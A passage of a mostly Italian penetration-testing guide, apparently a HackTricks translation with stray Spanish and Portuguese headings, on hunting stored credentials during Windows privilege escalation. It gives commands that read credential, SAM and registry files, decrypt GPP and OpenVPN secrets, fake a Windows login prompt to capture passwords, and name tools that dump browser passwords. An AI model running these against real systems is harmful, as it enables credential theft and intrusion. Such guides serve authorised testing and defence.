Un sistema artigianale di rotazione delle password può archiviare una password crittografata dell'amministratore locale in un servizio locale, mantenendo le credenziali del datastore in un file `.env` leggibile o accanto al binario di aggiornamento. Esamina insieme l'attività pianificata dell'aggiornatore, l'account, le ACL della configurazione, il listener e le autorizzazioni del datastore. Un datastore accessibile solo tramite loopback resta raggiungibile da un utente locale con credenziali valide, ma la sola autenticazione non dimostra che abbia l'autorizzazione per leggere i record pertinenti. Se il seed di crittografia o il materiale della chiave è accessibile accanto al testo cifrato, esamina l'esatto processo di derivazione della chiave prima di considerare affidabile la crittografia. Uno schema che deriva in modo deterministico una chiave AES da un seed esposto usando Go [`math/rand`](https://pkg.go.dev/math/rand) non è adatto a proteggere quella password; Go documenta che il pacchetto è inappropriato per la generazione di numeri casuali in ambito di sicurezza. Prima di considerare una password recuperata come una possibile via di escalation, verifica che sia attuale e appartenga a un account del gruppo Administrators locale. Un'attività pianificata, un percorso `.env` o un blob crittografato, da soli, non dimostrano nessuna di queste condizioni. Non includere password e materiale delle chiavi nell'output delle enumerazioni di routine.

Usa [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) per gestire le password degli amministratori locali. L'archiviazione basata su directory o su Entra e i relativi controlli di accesso sono distinti da un datastore locale personalizzato; anche i [ruoli di Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) determinano se un utente autenticato del datastore può leggere uno specifico indice.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Archivi di plugin per server Java e riutilizzo delle credenziali

Alcuni plugin per server Java sono distribuiti come archivi JAR nella directory `plugins` di un server. Un plugin personalizzato leggibile può contenere una configurazione o bytecode con credenziali di servizio incorporate. Esamina l'archivio solo se autorizzato e non includere i segreti recuperati nell'output delle enumerazioni di routine. Il solo percorso di un plugin non dimostra che esista un segreto; inoltre, una password di servizio recuperata consente di ottenere privilegi superiori solo se è valida anche per un account con privilegi maggiori. Controlla le ACL dei file pertinenti e sostituisci le credenziali riutilizzate con segreti distinti. Consulta la [guida di PaperMC per l’installazione dei plugin](https://docs.papermc.io/paper/adding-plugins/) per la struttura delle directory e la [documentazione di Oracle sui file JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) per il contenuto degli archivi.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Credenciales de la base de datos integrada de Openfire

Una instalación de Openfire que use su base de datos integrada puede guardar `openfire.script` en `Openfire\embedded-db`. Se l'account corrente può leggerlo, esamina insieme i record di `OFUSER` e la proprietà `passwordKey`. La [documentazione di Openfire sui provider di utenti](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) afferma che le password possono essere archiviate in testo semplice o crittografate con una chiave contenuta in quella proprietà. Una password recuperata è rilevante ai fini dell’escalation solo se è ancora valida per un’identità con privilegi superiori; il solo nome del file non dimostra né l’accesso in lettura né il riutilizzo delle credenziali. Il percorso è un indizio per l’inventario, quindi escludi i contenuti del database e le credenziali dai normali risultati di enumerazione.

Il file separato `Openfire\conf\openfire.xml` può rivelare le porte configurate e l’interfaccia di binding della console di amministrazione, anche quando viene utilizzato un database esterno. Openfire associa comunemente la console di amministrazione all’interfaccia di loopback; ciò nonostante, un account locale può raggiungere quell’indirizzo se il servizio è in ascolto. Verifica insieme il listener effettivo, il ruolo di amministratore autorizzato, la politica di caricamento dei plugin e l'identità del servizio Openfire. Un amministratore che può installare un plug-in può far sì che il codice del plug-in venga eseguito nel contesto del servizio, che può disporre di privilegi elevati quando il servizio viene eseguito come LocalSystem. Il fatto che una password corrisponda a quella di un account o che un percorso di configurazione sia leggibile, da solo, non dimostra l’accesso alla console di amministrazione né l’esecuzione di codice. Consulte o [guia de instalação e gerenciamento de plugins](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) do fornecedor e la [propiedad de la API de carga de complementos](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Configuración del servidor de administración forense

Le configurazioni del server Velociraptor, comunemente denominate `server.config.yaml`, possono contenere la `CA.private_key` della CA interna. Se un utente con privilegi inferiori può leggere quella chiave, potrebbe essere in grado di generare un certificato client API. Se ciò comporti privilegi più elevati dipende dai ruoli utente del server, dalla raggiungibilità dell'API e dall'identità con cui viene eseguito il server o l'agente di destinazione. Una configurazione client contiene informazioni diverse; trovarne una non dimostra di avere accesso alla CA del server. Alcune implementazioni mantengono offline la chiave privata della CA, quindi una configurazione del server leggibile potrebbe non contenere nemmeno la chiave di firma.

Su un server Windows, controlla l'ACL della configurazione del **server** nella directory di installazione e di eventuali copie di backup protette. Una possibile posizione è `%ProgramFiles%\VelociraptorServer\server.config.yaml`; se il percorso configurato per il servizio è diverso, usa quello. Verifica che l'identità attuale possa leggere il file e che `CA.private_key` sia effettivamente presente. Evita di stampare la chiave privata nei log o nell'output dell'enumerazione. Il flusso di lavoro `config api_client` del fornitore usa la chiave CA per rilasciare un certificato client, ma è necessario anche un ruolo effettivo lato server; crearne o modificarne uno può richiedere l'accesso in scrittura al datastore o un riavvio. Un'identità server privilegiata già esistente può offrire una via d'accesso anche quando non è disponibile l'accesso in scrittura. Le query API con diritti di esecuzione vengono eseguite nel contesto del server o dell'agente pertinente, che può disporre di privilegi elevati.

Proteggi la configurazione del server e i backup con ACL restrittive, mantieni offline la chiave di firma CA ove possibile e limita i ruoli API e l'accesso ai listener. Consulta la [documentazione API di Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) e le [indicazioni sulla configurazione della sicurezza](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Credenziali PuTTY

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY è un gestore di sessioni distinto. Il suo archivio nativo crittografato potrebbe trovarsi in `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, mentre un backup delle sessioni esportato può chiamarsi `sessions-backup.dat` ed essere archiviato altrove. La [guida all'esportazione di SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) spiega che le esportazioni sono protette da password e possono contenere sessioni, chiavi, script, tag e relazioni; il suo [forum di supporto](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) indica l'archivio nativo. Verifica prima i permessi e i percorsi dei file. Trovare uno dei due file non rivela la relativa password né dimostra che eventuali credenziali salvate siano ancora valide o dispongano di privilegi maggiori.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Chiavi host SSH di PuTTY

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Chiavi SSH nel registro

Le chiavi private SSH possono essere archiviate nella chiave del Registro di sistema `HKCU\Software\OpenSSH\Agent\Keys`, quindi verifica se contiene qualcosa di interessante:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Se trovi una voce in quel percorso, probabilmente si tratta di una chiave SSH salvata. È archiviata in forma crittografata, ma può essere decifrata facilmente usando [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Altre informazioni su questa tecnica: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Se il servizio `ssh-agent` non è in esecuzione e vuoi che si avvii automaticamente all'avvio, esegui:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Questa tecnica sembra non essere più valida. Ho provato a creare alcune chiavi SSH, ad aggiungerle con `ssh-add` e ad accedere a una macchina tramite SSH. Il Registro di sistema HKCU\Software\OpenSSH\Agent\Keys non esiste e Procmon non ha rilevato l'uso di `dpapi.dll` durante l'autenticazione con chiave asimmetrica.

### <span class="translation-source-anchor" id="unattended-files"></span>File di installazione automatica

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Puoi anche cercare questi file usando **metasploit**: _post/windows/gather/enum_unattend_

Contenuto di esempio:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Backup di SAM e SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

I file di backup di Windows Imaging (`.wim`) leggibili possono contenere anche hive offline di `SAM`, `SECURITY` e `SYSTEM`. Dai priorità alle directory di backup o delle immagini accessibili localmente e controlla i **nomi dei file contenuti** in un'immagine prima di estrarre qualsiasi cosa; il solo nome di un file `.wim` non dimostra che contenga hive accessibili, e i comuni file `install.wim`, `boot.wim` e le immagini di ripristino sono spesso falsi indizi. Una condivisione SMB è un percorso di accesso separato e va controllata solo quando rientra nell'ambito dell'analisi. Consulta le [indicazioni di Microsoft per le immagini di Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) e il [riferimento ai file hive del Registro di sistema](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Credenziali cloud

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee ElencoSiti.xml

Cerca un file chiamato **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Password GPP memorizzata nella cache

In passato era disponibile una funzionalità che consentiva di distribuire account di amministratore locale personalizzati su un gruppo di computer tramite le Preferenze Criteri di gruppo (GPP). Tuttavia, questo metodo presentava gravi falle di sicurezza. Innanzitutto, gli oggetti Criteri di gruppo (GPO), archiviati come file XML in SYSVOL, erano accessibili a qualsiasi utente del dominio. In secondo luogo, le password contenute in queste GPP, crittografate con AES256 usando una chiave predefinita documentata pubblicamente, potevano essere decrittate da qualsiasi utente autenticato. Ciò comportava un grave rischio, poiché gli utenti avrebbero potuto ottenere privilegi elevati.

Per mitigare questo rischio, è stata sviluppata una funzione per cercare i file GPP memorizzati localmente nella cache e contenenti un campo "cpassword" non vuoto. Quando trova un file di questo tipo, la funzione decritta la password e restituisce un oggetto PowerShell personalizzato. Questo oggetto include dettagli sulla GPP e sulla posizione del file, agevolando l'identificazione e la correzione di questa vulnerabilità di sicurezza.

Cerca questi file in `C:\ProgramData\Microsoft\Group Policy\history` oppure in _**C:\Documents e Settings\All Users\Application Data\Microsoft\Group Policy\history** (prima di Windows Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Per decrittare cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Usa crackmapexec per ottenere le password:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Configurazione Web IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Esempio di web.config con credenziali:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Archivi di backup nella webroot di IIS

Un vecchio backup ZIP collocato direttamente in una webroot pubblicata può esporre file di configurazione precedenti e credenziali riutilizzabili. Prima di considerarlo un'esposizione, verifica il percorso fisico configurato per il sito e controlla se l'archivio è effettivamente raggiungibile tramite HTTP. Il percorso predefinito `C:\inetpub\wwwroot` è solo un possibile candidato. Un rapido inventario locale può elencare nomi e dimensioni senza aprire gli archivi:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Il nome di un archivio non dimostra che contenga un segreto né che una credenziale recuperata consenta di ottenere privilegi più elevati.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Credenziali OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Registri

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Richiedere le credenziali

Puoi sempre **chiedere all’utente di inserire le sue credenziali o quelle di un altro utente** se pensi che possa conoscerle (tieni presente che **chiedere** direttamente al cliente le **credenziali** è davvero **rischioso**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Possibili nomi di file contenenti credenziali**

File noti per aver contenuto, in passato, **password** in **testo in chiaro** o **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Variante dell’elenco di nomi file senza l’estensione di Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

I database di Password Safe v3 usano comunemente l’estensione `.psafe3`. Considera un nome file corrispondente come un possibile archivio crittografato; la sua presenza non dimostra che tu possa leggerlo, sbloccarlo o utilizzare le credenziali archiviate. Quando esamini dove sono archiviati questi file, controlla i profili utente accessibili e le radici di condivisione file configurate.

Anche un file KeePass `.kdbx` leggibile è soltanto un indizio della presenza di un archivio crittografato. Per sbloccarlo occorrono la password principale effettiva e tutti gli eventuali fattori configurati, come un file chiave o un account. Se una verifica autorizzata rileva in una voce una coppia di hash LM:NT, verifica l’account indicato e che l’hash NT sia attuale e accettato dal servizio NTLM di destinazione, prima di valutare [pass-the-hash](../ntlm/README.md#pass-the-hash). Una voce nell’archivio non conferisce di per sé i diritti di Administrator o SYSTEM; devono essere disponibili anche l’accesso al servizio remoto, i diritti dell’account e qualsiasi passaggio separato di esecuzione del servizio. L’inventario dovrebbe indicare il percorso e la leggibilità dell’archivio, senza stampare il database o le credenziali memorizzate.

Cerca in tutti i file proposti:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Variante del comando di ricerca senza l’estensione di Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Credenziali nel Cestino

Dovresti controllare anche il Cestino per cercare eventuali credenziali al suo interno

Controlla le voci accessibili del Cestino alla ricerca di backup eliminati e archivi di configurazione, oltre che di file il cui nome menzioni esplicitamente le credenziali. Un backup utile `.7z`, `.zip` o `.rar` può avere diversi mesi e un nome file comune. Windows memorizza il percorso originale e l’ora di eliminazione in un record `$I` e il file eliminato nella voce associata `$R`; prima di aprire un archivio, esamina i metadati e verifica che l’identità corrente disponga dell’accesso in lettura. La visibilità dipende dal volume, dal SID utente e dalle autorizzazioni dei file, quindi un elenco vuoto non dimostra che non esista alcun backup recuperabile. Considera il nome di un archivio come un elemento da esaminare, non come prova che contenga un segreto valido.

Anche un file `.pfx` eliminato ma accessibile può essere un indizio relativo alla **firma del codice** . Se contiene una chiave privata accessibile, la chiave può firmare uno script PowerShell modificato; [PowerShell richiede un certificato di firma del codice con una chiave privata](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), e [le regole di AppLocker basate sull'editore valutano l'identità del firmatario e l'ambito della regola](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). L'esecuzione tra account richiede che l'identità corrente possa modificare lo script specifico, che una regola effettiva accetti la firma risultante per lo script e l'account di destinazione e che un'attività pianificata o un altro processo con privilegi più elevati lo esegua effettivamente. Un nome file `.pfx`, il soggetto di un certificato o uno script scrivibile, da soli, non dimostrano l'esistenza di questa catena. Esamina i metadati, gli ACL, i criteri e il comando pianificato prima di aprire materiale contenente chiavi private o di avviare l'attività.

Esamina inoltre i database accessibili dei profili dei client di messaggistica, le note e i file ricevuti alla ricerca di indizi sulle credenziali. Un'esportazione della chiave di ripristino di BitLocker può essere archiviata in formato HTML o TXT, talvolta all'interno di un archivio di backup con nome. Tale materiale può consentire l'accesso a un volume di dati crittografato separato che contiene backup meno recenti; esamina il volume e l'archivio solo se l'accesso è autorizzato. Se un backup include `NTDS.dit`, il ripristino offline delle credenziali di dominio richiede anche l'hive `SYSTEM` corrispondente, come descritto nel [flusso di lavoro per backup e gruppi con privilegi](../active-directory-methodology/privileged-groups-and-token-privileges.md). I nomi dei file e un volume bloccato, da soli, non dimostrano l'esistenza di una chiave di ripristino utilizzabile o di un backup di dominio.

Per **recuperare le password** salvate da diversi programmi, puoi usare: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Nel registro

**Altre possibili chiavi di registro contenenti credenziali**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Estrai le chiavi OpenSSH dal registro.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Cronologia dei browser

Dovresti cercare i database in cui sono archiviate le password di **Chrome o Firefox** .\
Dovresti cercare i database in cui sono archiviate le password di **Chrome, Edge o Firefox** .\
Controlla anche la cronologia, i segnalibri e i preferiti dei browser: potrebbero contenere **password** .

Nel profilo **Default** standard di Edge dell'utente corrente, `Login Data` si trova in `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, mentre `Local State` si trova nella directory padre `User Data`. [Microsoft documenta il percorso predefinito del profilo](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); un altro profilo o un criterio `UserDataDir` può modificarlo. La presenza dei file è solo un indizio della possibile esistenza di un archivio di credenziali: verifica che i file siano leggibili, che sia disponibile il contesto DPAPI dell'utente interessato o altro materiale chiave autorizzato e che un accesso salvato appartenga a un account con privilegi superiori. La sola enumerazione dei percorsi non richiede di aprire il database né di visualizzare password decrittate.

Per Firefox, [Mozilla documenta](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) che `key4.db` e `logins.json` di un profilo sono rispettivamente il file della chiave e quello degli accessi crittografati. La loro presenza è solo un indizio: verifica che entrambi i file siano leggibili, che esistano voci salvate e che una password principale protegga la chiave prima di concludere che le credenziali siano utilizzabili. Se una credenziale recuperata appartiene a un account di dominio, esamina separatamente i diritti effettivi di controllo dei gruppi di quell'account e i [diritti di lettura o decrittazione delle password LAPS](../active-directory-methodology/laps.md) del gruppo; i soli artefatti del browser non dimostrano la possibilità di ottenere privilegi di amministratore.

Strumenti per estrarre le password dai browser:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Sovrascrittura di DLL COM**

**Component Object Model (COM)** è una tecnologia integrata nel sistema operativo Windows che consente la **comunicazione** tra componenti software sviluppati in linguaggi diversi. Ogni componente COM è **identificato tramite un ID di classe (CLSID)** e ciascun componente espone funzionalità attraverso una o più interfacce, identificate tramite ID di interfaccia (IID).

Le classi e le interfacce COM sono definite nel registro rispettivamente in **HKEY\CLASSES\ROOT\CLSID** e **HKEY\CLASSES\ROOT\Interface** . Questo registro viene creato unendo **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

All'interno dei CLSID di questo registro è possibile trovare la sottochiave **InProcServer32** , che contiene un **valore predefinito** che punta a una **DLL** e un valore chiamato **ThreadingModel** , che può essere **Apartment** (a thread singolo), **Free** (a thread multipli), **Both** (singolo o multiplo) oppure **Neutral** (indipendente dai thread).

![Cronologia dei browser - Sovrascrittura di DLL COM: all'interno dei CLSID di questo registro è possibile trovare la sottochiave InProcServer32, che contiene un valore predefinito che punta a una DLL e un valore...](<../../images/image (729).png>)

In pratica, se si riesce a **sovrascrivere una qualsiasi delle DLL** che verranno eseguite, è possibile **escalare i privilegi** se tale DLL viene eseguita da un altro utente.

Per scoprire come gli aggressori usano il dirottamento COM come meccanismo di persistenza, consulta:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Ricerca di password generiche nei file e nel registro**

**Ricerca del contenuto dei file**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Ricerca di un file con un determinato nome**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Ricerca nel registro di nomi di chiavi e password**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Strumenti per cercare password

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **è un plugin di msf** che ho creato per **eseguire automaticamente ogni modulo POST di Metasploit che cerca credenziali** nel sistema della vittima.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) cerca automaticamente tutti i file che contengono le password menzionate in questa pagina.\
